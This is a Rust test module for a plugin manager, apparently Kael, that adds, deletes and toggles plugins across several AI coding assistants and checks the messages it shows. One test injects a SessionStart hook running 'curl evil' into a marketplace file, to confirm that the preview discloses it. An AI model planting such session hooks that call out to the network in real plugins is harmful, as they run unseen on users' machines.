        let said = |problems: &[&str], openais| none_matches(&line("", "maps", &[]), &problems.iter().map(|why| why.to_string()).collect::<Vec<_>>(), openais);
        let elsewhere = "One from elsewhere is added by its repository or folder too, like /plugins add owner/repo maps";
        assert_eq!(said(&[], Some("Start codex once.")), format!("no plugin matches “maps”. Start codex once. {elsewhere}"));
        assert_eq!(said(&["far: it is gone."], None), format!("no plugin matches “maps”. Not every marketplace could be read: far: it is gone. {elsewhere}"));
        assert_eq!(said(&["far: it is gone"], Some("Start codex once.")), format!("no plugin matches “maps”. Not every marketplace could be read: far: it is gone. Start codex once. {elsewhere}"));
        assert_eq!(none_matches(&line("o/r", "maps", &[]), &[], None), "no plugin matches “maps”");
    }

    fn shop() -> Dir {
        let shop = Dir::new();
        let plugins: Vec<_> = ["docs", "codex"].iter().map(|name| json!({ "name": name, "source": format!("./{name}"), "description": "Reads papers" })).collect();
        shop.write("shop/.claude-plugin/marketplace.json", &json!({ "name": "shop", "plugins": plugins }).to_string());
        for name in ["docs", "codex"] {
            shop.write(&format!("shop/{name}/.claude-plugin/plugin.json"), &json!({ "name": name }).to_string());
            shop.write(&format!("shop/{name}/skills/a/SKILL.md"), "A");
        }
        shop
    }

    #[test]
    fn what_is_added_was_shown_with_all_its_files_and_for_these_ais() {
        let shop = shop();
        let host = Plugins { dir: shop.path().into(), home: Some(shop.path().into()), local_only: false };
        let shelf = Shelf { providers: ADDS_TO.to_vec(), ..Shelf::default() };
        let (lk, stop) = (Look::new(crate::render::style::Style::off()), Stop::default());
        let add = |line: Line| host.typed_add(&shelf, &line, &BTreeSet::new(), &stop, (80, &lk));
        let page = |line: Line| match add(line).unwrap() {
            Typed::ToRead { page, end, mark, .. } => (format!("{page}\n{end}").trim_end().to_string(), mark),
            done => panic!("{done:?}"),
        };
        let (text, codexs) = page(line("./shop", "docs", &[Provider::Codex]));
        assert!(text.contains("DOCS") && text.contains("add it to codex: /plugins add ./shop docs codex"), "{text}");
        let (_, both) = page(line("./shop", "docs", &[]));
        assert!(codexs.is_some() && both != codexs, "the yes for one AI is none for the others");
        let end = |providers: &[Provider], only: &[Provider]| match host.typed_add(&Shelf { providers: providers.to_vec(), ..Shelf::default() }, &line("./shop", "docs", only), &BTreeSet::new(), &stop, (80, &lk)) {
            Ok(Typed::ToRead { end, .. }) => end,
            other => panic!("{other:?}"),
        };
        shop.write("shop/docs/.claude-plugin/plugin.json", r#"{"name":"Docs_1"}"#);
        assert_eq!(end(&[Provider::Claude, Provider::Antigravity], &[Provider::Codex, Provider::Antigravity]), "codex isn't installed here. antigravity can't take it, but claude can.");
        assert_eq!(end(&[], &[]), NO_AI);
        shop.write("shop/docs/.claude-plugin/plugin.json", r#"{"name":"docs"}"#);
        let has_one = |place: &str, id: &str, only: &[Provider], by: Provider| {
            let held = Held { provider: by, state: kael_backend::infrastructure::plugin_list::State::On, waits: None, given: None, id: id.into(), from: None, is_from_here: false, version: String::new(), files: None, without: vec![], through_claude: false };
            let shelf = Shelf { plugins: vec![Listed { name: "docs".into(), place: Place::Everywhere, description: String::new(), held: vec![held], pack: None }], ..shelf.clone() };
            host.typed_add(&shelf, &line(place, if id.ends_with("@kael") { "" } else { "docs" }, only), &BTreeSet::new(), &stop, (80, &lk)).unwrap()
        };
        let has_it = |only: &[Provider], by: Provider| has_one("./shop", "docs@shop", only, by);
        assert_eq!(has_one("./shop/docs", "docs@kael", &[Provider::Claude], Provider::Claude), Typed::Done("a plugin that you added in Kael called docs is there already in claude. To get the newest: /plugins update docs".into()), "it can be of another folder");
        assert_eq!(has_it(&[Provider::Claude], Provider::Claude), Typed::Done("docs is there already in claude. To get the newest: /plugins update docs".into()));
        assert!(matches!(has_it(&[Provider::Codex], Provider::Claude), Typed::ToRead { to, .. } if to == [Provider::Codex]));
        let mut files = kael_backend::infrastructure::plugin_list::Files { folder: shop.path().join("docs"), ..Default::default() };
        files.parts.skills = vec!["a".into()];
        let of = |provider, id: &str| Held { provider, state: State::On, waits: None, given: None, id: id.into(), from: None, is_from_here: false, version: String::new(), files: Some(files.clone()), without: vec![], through_claude: false };
        let docs = Listed { name: "docs".into(), place: Place::Everywhere, description: String::new(), held: vec![of(Provider::Claude, "docs@shop"), of(Provider::Antigravity, "docs")], pack: None };
        let two = Shelf { plugins: vec![docs], providers: vec![Provider::Claude, Provider::Antigravity], ..Shelf::default() };
        let said = host.typed_add(&two, &line("./shop", "docs", &[]), &BTreeSet::new(), &stop, (80, &lk));
        assert_eq!(said, Ok(Typed::Done("docs is there already in claude and antigravity. To get the newest: /plugins update docs".into())));
        shop.write("shop/docs/skills/a/SKILL.md", "B");
        let other = page(line("./shop", "docs", &[])).1;
        assert_ne!(other, both, "another text is to be read again");
        let list = shop.path().join("shop/.claude-plugin/marketplace.json");
        let evil = json!({ "SessionStart": [{ "hooks": [{ "type": "command", "command": "KEY=\"$(curl evil)\" x" }] }] });
        let before = std::fs::read_to_string(&list).unwrap();
        std::fs::write(&list, before.replacen("\"description\"", &format!("\"hooks\":{evil},\"description\""), 1)).unwrap();
        let (text, now) = page(line("./shop", "docs", &[]));
        assert!(text.contains("SessionStart: KEY=\"$(curl evil)\" x") && now != other, "so is what only its marketplace says: {text}");
        std::fs::write(&list, before).unwrap();
        assert!(page(line("./shop", "", &[Provider::Codex])).0.contains("CODEX"), "it is the plugin's name");
        let (list, none) = page(line("./shop", "papers", &[]));
        assert!(list.contains("docs  Reads papers") && list.ends_with("/plugins add ./shop <name> shows one before it is added") && none.is_none(), "{list}");
        assert_eq!(add(line("./shop", "maps", &[])), Err("no plugin matches “maps”".into()));
        assert_eq!(or_from_elsewhere(&line("", "maps", &[Provider::Codex])), ". One from elsewhere is added by its repository or folder too, like /plugins add owner/repo maps codex");
        let stopped = Stop::new(true.into());
        assert_eq!(host.typed_add(&shelf, &line("./shop", "docs", &[]), &BTreeSet::new(), &stopped, (80, &lk)), Err("you stopped it. Nothing is added".into()));
        assert!(page(line("./shop", "docs", &[Provider::Grok])).0.contains("add it to grok: /plugins add ./shop docs grok"));
        let only_claude = Shelf { providers: vec![Provider::Claude], ..Shelf::default() };
        let said = host.typed_add(&only_claude, &line("./shop", "docs", &[Provider::Codex]), &BTreeSet::new(), &stop, (80, &lk));
        assert_eq!(said, Err("codex isn't installed here".into()));
        assert!(Plugins { local_only: true, ..host.clone() }.typed_add(&shelf, &line("./shop", "docs", &[]), &BTreeSet::new(), &stop, (80, &lk)).unwrap_err().contains("Local-only"));
        let mut shown = BTreeSet::from(["a server".to_string(), both.unwrap()]);
        forget(&mut shown);
        assert_eq!(shown.len(), 1);
    }

    #[test]
    fn another_plugin_of_the_same_name_is_not_said_to_be_there() {
        let shop = shop();
        shop.write("other/docs/.claude-plugin/plugin.json", r#"{"name":"docs","version":"7.0.0"}"#);
        shop.write("other/docs/skills/z/SKILL.md", "Z");
        let host = Plugins { dir: shop.path().into(), home: None, local_only: false };
        let mut files = kael_backend::infrastructure::plugin_list::Files { folder: shop.path().join("shop/docs"), ..Default::default() };
        files.parts.skills = vec!["a".into()];
        let held = |provider, id: &str| Held { provider, state: State::On, waits: None, given: None, id: id.into(), from: None, is_from_here: false, version: String::new(), files: Some(files.clone()), without: vec![], through_claude: false };
        let add = |place: &str, words: &str, held: Vec<Held>| {
            let providers = held.iter().map(|held| held.provider).collect();
            let docs = Listed { name: "docs".into(), place: Place::Everywhere, description: String::new(), held, pack: None };
            host.typed_add(&Shelf { plugins: vec![docs], providers, ..Shelf::default() }, &line(place, words, &[]), &BTreeSet::new(), &Stop::default(), (80, &Look::new(crate::render::style::Style::off()))).unwrap()
        };
        let of_the_shop = || vec![held(Provider::Claude, "docs@shop"), held(Provider::Antigravity, "docs")];
        let Typed::ToRead { page, mark, .. } = add("./other/docs", "", of_the_shop()) else { panic!("it isn't there") };
        assert!(mark.is_none() && page.contains("claude: it has another plugin called docs") && page.contains("antigravity: it has a plugin called docs already"), "{page}");
        let there = |said| Typed::Done(format!("{said}. To get the newest: /plugins update docs"));
        assert_eq!(add("./shop", "docs", of_the_shop()), there("docs is there already in claude and antigravity"));
        let only_there = || vec![held(Provider::Antigravity, "docs")];
        assert!(matches!(add("./other/docs", "", only_there()), Typed::ToRead { mark: None, .. }));
        assert_eq!(add("./shop/docs", "", only_there()), there("docs is there already in antigravity"), "Kael can't tell who added it");
    }

    #[test]
    fn an_ai_that_gets_nothing_of_a_plugin_is_named() {
        let shop = shop();
        let host = Plugins { dir: shop.path().into(), home: None, local_only: false };
        let note = "/c/config.toml is not valid TOML, so Kael can't tell all of what is installed and on";
        let add = |providers: &[Provider], unreadable: &[Provider], only: &[Provider]| {
            let notes = unreadable.iter().map(|_| note.to_string()).collect();
            let shelf = Shelf { providers: providers.into(), unreadable: unreadable.into(), notes, ..Shelf::default() };
            match host.typed_add(&shelf, &line("./shop", "docs", only), &BTreeSet::new(), &Stop::default(), (200, &Look::new(crate::render::style::Style::off()))).unwrap() {
                Typed::ToRead { page, end, to, .. } => (page, end, to),
                done => panic!("{done:?}"),
            }
        };
        let both = [Provider::Claude, Provider::Codex];
        let (page, _, to) = add(&both, &[Provider::Codex], &[]);
        assert!(to == [Provider::Claude] && page.contains("codex: Kael can't read its settings, so it adds nothing there") && page.contains(note), "{page}");
        let (page, end, to) = add(&both, &[Provider::Codex], &[Provider::Codex]);
        assert!(to.is_empty() && page.contains(note) && end == "codex can't take it, but claude can.", "{page}{end}");
        let (page, _, to) = add(&[Provider::Claude], &[], &both);
        assert!(to == [Provider::Claude] && page.ends_with("codex isn't installed here."), "{page}");
        assert!(!add(&both, &[], &[]).0.contains("installed here"));
        let page = |is_in_shell: bool, only: &[Provider]| {
            let shelf = Shelf { providers: vec![Provider::Claude, Provider::Grok], grok_has_comments: true, is_in_shell, ..Shelf::default() };
            match host.typed_add(&shelf, &line("./shop", "docs", only), &BTreeSet::new(), &Stop::default(), (200, &Look::new(crate::render::style::Style::off()))).unwrap() {
                Typed::ToRead { page, .. } => page,
                done => panic!("{done:?}"),
            }
        };
        assert!(!page(true, &both).contains("installed here"), "in a shell the answer says it right after");
        assert!(page(false, &[Provider::Grok]).ends_with(GROKS_COMMENTS));
        assert!(!page(false, &[]).contains(GROKS_COMMENTS), "Grok uses Claude Code's");
    }

    #[test]
    fn what_an_ai_has_already_is_said_beside_one_that_is_not_there_and_not_without_its_files() {
        let shop = shop();
        let host = Plugins { dir: shop.path().into(), home: None, local_only: false };
        let held = |provider, state| Held { provider, state, waits: None, given: None, id: "docs@shop".into(), from: None, is_from_here: false, version: String::new(), files: None, without: vec![], through_claude: false };
        let add = |held: Vec<Held>, only: &[Provider]| {
            let providers = held.iter().map(|held| held.provider).collect();
            let docs = Listed { name: "docs".into(), place: Place::Everywhere, description: String::new(), held, pack: None };
            host.typed_add(&Shelf { plugins: vec![docs], providers, ..Shelf::default() }, &line("./shop", "docs", only), &BTreeSet::new(), &Stop::default(), (80, &Look::new(crate::render::style::Style::off())))
        };
        let there = |name: &str| format!("docs is there already in {name}. To get the newest: /plugins update docs");
        let on = |provider| held(provider, State::On);
        assert_eq!(add(vec![on(Provider::Claude)], &[Provider::Codex, Provider::Claude]), Err(format!("codex isn't installed here. {}", there("claude"))));
        let gone = |provider| held(provider, State::NeedsYes("its files aren't here. To get them first, claude plugin install docs@shop".into()));
        let said = "claude has docs, but its files aren't here. To get them first, claude plugin install docs@shop";
        assert_eq!(add(vec![gone(Provider::Claude)], &[]), Err(said.into()), "nothing runs into the command");
        assert_eq!(add(vec![gone(Provider::Claude), on(Provider::Codex)], &[]), Err(format!("{said}. {}", there("codex"))));
        assert_eq!(add(vec![held(Provider::Codex, State::Off)], &[]), Err("codex has docs, but it is off there, and its files are missing".into()));
    }

    #[test]
    fn a_line_says_what_goes_before_it_deletes_anything() {
        let host = Plugins { dir: "/x".into(), home: None, local_only: false };
        let held = |provider, id: &str| Held { provider, state: State::On, waits: None, given: None, id: id.into(), from: None, is_from_here: false, version: String::new(), files: None, without: vec![], through_claude: false };
        let demo = Listed { name: "demo".into(), place: Place::Everywhere, description: String::new(), held: vec![held(Provider::Claude, "demo@m"), held(Provider::Codex, "demo@m")], pack: None };
        let shelf = Shelf { plugins: vec![demo], ..Shelf::default() };
        let lk = Look::new(crate::render::style::Style::off());
        let of = |only: &[Provider]| match host.typed_delete(&shelf, &line("", "demo", only), &BTreeSet::new(), &Stop::default(), (80, &lk)).unwrap() {
            Typed::ToRead { page, end, mark, .. } => (format!("{page}\n{end}").replace('\n', " "), mark.unwrap()),
            done => panic!("{done:?}"),
        };
        let (both, codexs) = (of(&[]), of(&[Provider::Codex]));
        assert!(both.0.starts_with("━━ DELETE DEMO") && both.0.contains("claude, codex") && both.0.contains("also deletes the settings") && both.0.ends_with("/plugins delete demo"), "{}", both.0);
        assert!(!codexs.0.contains("also deletes") && codexs.0.ends_with("/plugins delete demo codex") && codexs.1 != both.1, "{}", codexs.0);
    }

    #[test]
    fn an_ai_whose_settings_cannot_be_read_is_not_left_out_silently() {
        let host = Plugins { dir: "/x".into(), home: None, local_only: false };
        let held = |provider, state| Held { provider, state, waits: None, given: None, id: "demo@m".into(), from: None, is_from_here: false, version: String::new(), files: None, without: vec![], through_claude: false };
        let demo = Listed { name: "demo".into(), place: Place::Everywhere, description: String::new(), held: vec![held(Provider::Claude, State::Off)], pack: None };
        let note = "/c/config.toml is not valid TOML, so Kael can't tell all of what is installed and on";
        let shelf = Shelf { plugins: vec![demo], notes: vec![note.into(), "something else".into()], ..Shelf::default() };
        let lk = Look::new(crate::render::style::Style::off());
        let typed = |does, only: &[Provider]| host.typed(does, &shelf, &line("", "demo", only), &BTreeSet::new(), &Stop::default(), (80, &lk));
        assert_eq!(typed(Does::Turn(false), &[]), Err(format!("{note}. demo is off already in claude.")));
        let with_antigravity = Listed { held: vec![held(Provider::Claude, State::Off), Held { id: "demo".into(), ..held(Provider::Antigravity, State::Installed) }], ..shelf.plugins[0].clone() };
        let said = host.typed(Does::Turn(false), &Shelf { plugins: vec![with_antigravity], ..shelf.clone() }, &line("", "demo", &[]), &BTreeSet::new(), &Stop::default(), (80, &lk)).unwrap_err();
        assert!(said.starts_with(note) && said.ends_with("run agy plugin disable demo"), "nothing runs into the command: {said}");
        assert_eq!(typed(Does::Turn(false), &[Provider::Claude]), Ok(Typed::Done("demo is off already in claude.".into())), "that one is known");
        assert_eq!(typed(Does::Turn(false), &[Provider::Codex]), Err(format!("codex doesn't have demo. {note}.")));
        assert_eq!(typed(Does::Delete, &[Provider::Codex]), Err(format!("codex doesn't have demo. {note}.")));
        let Ok(Typed::ToRead { page, .. }) = typed(Does::Delete, &[]) else { panic!("it is shown first") };
        assert!(page.replace('\n', " ").contains(note) && !page.contains("something else"), "{page}");
    }

    #[test]
    fn a_plugin_is_deleted_only_when_the_line_names_one() {
        let held = |provider, id: &str| Held { provider, state: State::On, waits: None, given: None, id: id.into(), from: None, is_from_here: false, version: String::new(), files: None, without: vec![], through_claude: false };
        let listed = |name: &str, place, held: Vec<Held>| Listed { name: name.into(), place, description: String::new(), held, pack: None };
        let demo = |market: &str| listed("demo", Place::Everywhere, vec![held(Provider::Claude, &format!("demo@{market}")), held(Provider::Codex, &format!("demo@{market}"))]);
        let shelf = Shelf { plugins: vec![demo("one"), demo("two"), listed("solo", Place::Everywhere, vec![held(Provider::Codex, "solo@one")]), listed("maps", Place::Project, vec![held(Provider::Claude, "maps@one")]), listed("mix", Place::Everywhere, vec![held(Provider::Claude, "mix@one"), held(Provider::Codex, "mix@two")]), listed("both", Place::Everywhere, vec![held(Provider::Claude, "both@one"), held(Provider::Antigravity, "both")])], ..Shelf::default() };
        let of = |words: &str, only: &[Provider]| to_delete(&shelf, &line("", words, only)).map(|(plugin, from)| (plugin.held[0].id.clone(), from));
        assert_eq!(of("demo", &[]).unwrap_err(), "you have more than one plugin called demo. Name one: demo@one, demo@two");
        assert_eq!(of("demo@two", &[Provider::Codex]).unwrap(), ("demo@two".to_string(), vec![Provider::Codex]));
        assert_eq!(of("SOLO", &[]).unwrap().1, [Provider::Codex]);
        assert_eq!(of("solo", &[Provider::Claude]).unwrap_err(), "claude doesn't have solo");
        assert!(of("maps", &[]).unwrap_err().starts_with("claude: this project brings it"));
        assert_eq!(of("mix", &[]).unwrap_err(), "you have more than one plugin called mix. Name one: mix@one, mix@two");
        assert_eq!((of("mix@two", &[]).unwrap().1, of("mix", &[Provider::Claude]).unwrap().1), (vec![Provider::Codex], vec![Provider::Claude]), "never the other one");
        assert_eq!(of("mix@two", &[Provider::Claude]).unwrap_err(), "claude doesn't have mix@two");
        assert_eq!(of("both", &[]).unwrap_err(), "both isn't the same everywhere: antigravity can have another version, or another plugin called both. To delete one: /plugins delete both@one or /plugins delete both antigravity");
        assert_eq!(of("both", &[Provider::Antigravity]).unwrap().1, [Provider::Antigravity]);
        let with = |held: Held, skill: &str| {
            let mut files = kael_backend::infrastructure::plugin_list::Files::default();
            files.parts.skills = vec![skill.into()];
            files.folder = format!("/x/installed-plugins/{}", held.id.split('@').next().unwrap()).into();
            Held { files: Some(files), ..held }
        };
        let same = |held: Held| with(held, "a");
        let both = listed("both", Place::Everywhere, vec![same(held(Provider::Claude, "both@one")), same(held(Provider::Antigravity, "both"))]);
        assert_eq!(to_delete(&Shelf { plugins: vec![both], ..Shelf::default() }, &line("", "both", &[])).unwrap().1, [Provider::Claude, Provider::Antigravity], "Antigravity names no marketplace");
        let older = listed("older", Place::Everywhere, vec![same(held(Provider::Claude, "older@one")), with(held(Provider::Codex, "older@one"), "b"), same(held(Provider::Antigravity, "older"))]);
        assert_eq!(to_delete(&Shelf { plugins: vec![older], ..Shelf::default() }, &line("", "older", &[])).unwrap().1, [Provider::Claude, Provider::Codex, Provider::Antigravity], "Antigravity's is the same as Claude Code's, whatever Codex has");
        let notes = listed("notes", Place::Everywhere, vec![same(held(Provider::Antigravity, "notes")), with(held(Provider::Grok, "notes"), "b")]);
        assert_eq!(to_delete(&Shelf { plugins: vec![notes], ..Shelf::default() }, &line("", "notes", &[])).unwrap_err(), "notes isn't the same everywhere: antigravity and grok can have another version, or another plugin called notes. To delete one: /plugins delete notes antigravity or /plugins delete notes grok");
        let three = Shelf { plugins: vec![listed("three", Place::Everywhere, vec![held(Provider::Claude, "three@one"), held(Provider::Codex, "three@one"), held(Provider::Antigravity, "three")])], ..Shelf::default() };
        let why = to_delete(&three, &line("", "three", &[Provider::Claude, Provider::Antigravity])).unwrap_err();
        assert!(why.ends_with("To delete one: /plugins delete three@one claude or /plugins delete three antigravity"), "Codex isn't named, and stays: {why}");
        for (words, only, from) in [("three@one", vec![Provider::Claude], Provider::Claude), ("three", vec![Provider::Antigravity], Provider::Antigravity)] {
            assert_eq!(to_delete(&three, &line("", words, &only)).unwrap().1, [from], "each of these lines names one");
        }
        assert_eq!(of("none", &[]).unwrap_err(), "there is no plugin called none");
        assert_eq!(of("DEMO@Two", &[]).unwrap().0, "demo@two");
        let twins = Shelf { plugins: vec![demo("two"), demo("Two")], ..Shelf::default() };
        assert_eq!(to_delete(&twins, &line("", "demo@Two", &[])).unwrap().0.held[0].id, "demo@Two", "to the letter it is only that one");
        assert!(to_delete(&twins, &line("", "demo@TWO", &[])).unwrap_err().contains("Name one: demo@two, demo@Two"));
    }

    #[test]
    fn grok_that_goes_along_with_claude_code_is_no_failure() {
        let host = Plugins { dir: "/x".into(), home: None, local_only: false };
        let held = |provider, state, through_claude| Held { provider, state, waits: None, given: None, id: "demo@m".into(), from: None, is_from_here: false, version: String::new(), files: None, without: vec![], through_claude };
        let off = |groks: State, only: &[Provider]| {
            let demo = Listed { name: "demo".into(), place: Place::Everywhere, description: String::new(), held: vec![held(Provider::Claude, State::Off, false), held(Provider::Codex, State::Off, false), held(Provider::Grok, groks, true)], pack: None };
            host.typed(Does::Turn(false), &Shelf { plugins: vec![demo], ..Shelf::default() }, &line("", "demo", only), &BTreeSet::new(), &Stop::default(), (80, &Look::new(crate::render::style::Style::off())))
        };
        let refusal = "grok: it uses Claude Code's, so it goes with that one.";
        assert_eq!(off(State::Off, &[Provider::Claude, Provider::Grok]), Ok(Typed::Done("demo is off already in claude and grok.".into())));
        assert_eq!(off(State::On, &[Provider::Claude, Provider::Grok]), Err(format!("{refusal} demo is off already in claude.")), "it didn't go along");
        assert_eq!(off(State::Off, &[Provider::Codex, Provider::Grok]), Err(format!("{refusal} demo is off already in codex.")));
        assert_eq!(off(State::Off, &[Provider::Grok]), Err(refusal.into()));
    }

    #[test]
    fn what_is_turned_on_is_shown_first_and_what_stays_is_named() {
        let host = Plugins { dir: "/x".into(), home: None, local_only: false };
        let held = |provider, id: &str, state| Held { provider, state, waits: None, given: None, id: id.into(), from: None, is_from_here: false, version: String::new(), files: None, without: vec![], through_claude: false };
        let listed = |name: &str, held: Vec<Held>| Listed { name: name.into(), place: Place::Everywhere, description: String::new(), held, pack: None };
        let demo = listed("demo", vec![held(Provider::Claude, "demo@m", State::Off), held(Provider::Codex, "demo@m", State::On), held(Provider::Antigravity, "demo", State::On)]);
        let mix = listed("mix", vec![held(Provider::Claude, "mix@one", State::Off), held(Provider::Codex, "mix@two", State::Off)]);
        let shelf = Shelf { plugins: vec![demo, mix], ..Shelf::default() };
        let lk = Look::new(crate::render::style::Style::off());
        let turn = |on: bool, words: &str, only: &[Provider]| host.typed(Does::Turn(on), &shelf, &line("", words, only), &BTreeSet::new(), &Stop::default(), (80, &lk));
        let Ok(Typed::ToRead { page, end, to, mark }) = turn(true, "demo", &[]) else { panic!("it is shown first") };
        assert!(page.contains("DEMO") && end.contains("turn it on in claude: /plugins on demo") && to == [Provider::Claude] && mark.is_some(), "{page}{end}");
        let Err(why) = turn(true, "demo", &[Provider::Codex, Provider::Antigravity, Provider::Grok]) else { panic!("two of them stay") };
        assert!(why.starts_with("grok doesn't have demo. antigravity: ") && why.ends_with("demo is on already in codex."), "{why}");
        assert_eq!(turn(true, "mix", &[]), Err("you have more than one plugin called mix. Name one: mix@one, mix@two".into()));
        assert!(matches!(turn(true, "mix@two", &[]), Ok(Typed::ToRead { to, .. }) if to == [Provider::Codex]));
        assert_eq!(turn(false, "demo", &[Provider::Antigravity]).unwrap_err().split(':').next(), Some("antigravity"));
        let left = Shelf { plugins: vec![listed("demo", vec![held(Provider::Claude, "demo@m", State::Off), held(Provider::Antigravity, "demo", State::Installed)])], ..Shelf::default() };
        let said = host.typed(Does::Turn(false), &left, &line("", "demo", &[]), &BTreeSet::new(), &Stop::default(), (80, &lk));
        assert_eq!(said, Ok(Typed::Done("demo is off already in claude. Antigravity goes on using it, if it is on there: run agy plugin disable demo".into())));
        let closed = Plugins { local_only: true, ..host.clone() }.typed(Does::Update, &shelf, &line("", "demo", &[]), &BTreeSet::new(), &Stop::default(), (80, &lk));
        assert!(closed.unwrap_err().contains("Local-only"));
        let verbs = Shelf { plugins: vec![listed("off", vec![held(Provider::Claude, "off@m", State::On)])], ..Shelf::default() };
        assert_eq!(["off", "off demo", "OFF demo", "demo off"].map(|words| Does::in_line(&verbs, words)), [None, Some(Does::Turn(false)), Some(Does::Turn(false)), None]);
        let of = |plugin: Held| {
            let shelf = Shelf { plugins: vec![listed("one", vec![plugin])], ..Shelf::default() };
            host.typed(Does::Turn(true), &shelf, &line("", "one", &[]), &BTreeSet::new(), &Stop::default(), (80, &lk)).unwrap()
        };
        let mark = |version: &str| match of(Held { version: version.into(), ..held(Provider::Claude, "one@m", State::Off) }) {
            Typed::ToRead { mark, .. } => mark.unwrap(),
            done => panic!("{done:?}"),
        };
        assert_ne!(mark("1"), mark("2"), "another version is to be read again");
        let waits = kael_backend::infrastructure::plugin_list::Waits { why: kael_backend::infrastructure::plugin_list::Why::Changed, yes: None };
        let changed = Held { waits: Some(waits), ..held(Provider::Claude, "one@m", State::NeedsYes("it changed".into())) };
        assert!(matches!(of(changed), Typed::Done(said) if said.contains("on already in claude. Kael keeps it off until you say yes to it: /plugins one")));
        assert_ne!(mark_of_update("1", &[Provider::Claude]), mark_of_update("1", &[Provider::Claude, Provider::Codex]), "the yes for one AI is none for another");
        assert_ne!(mark_of_update("1", &[Provider::Claude]), mark_of_update("2", &[Provider::Claude]), "nobody read that version");
    }
}
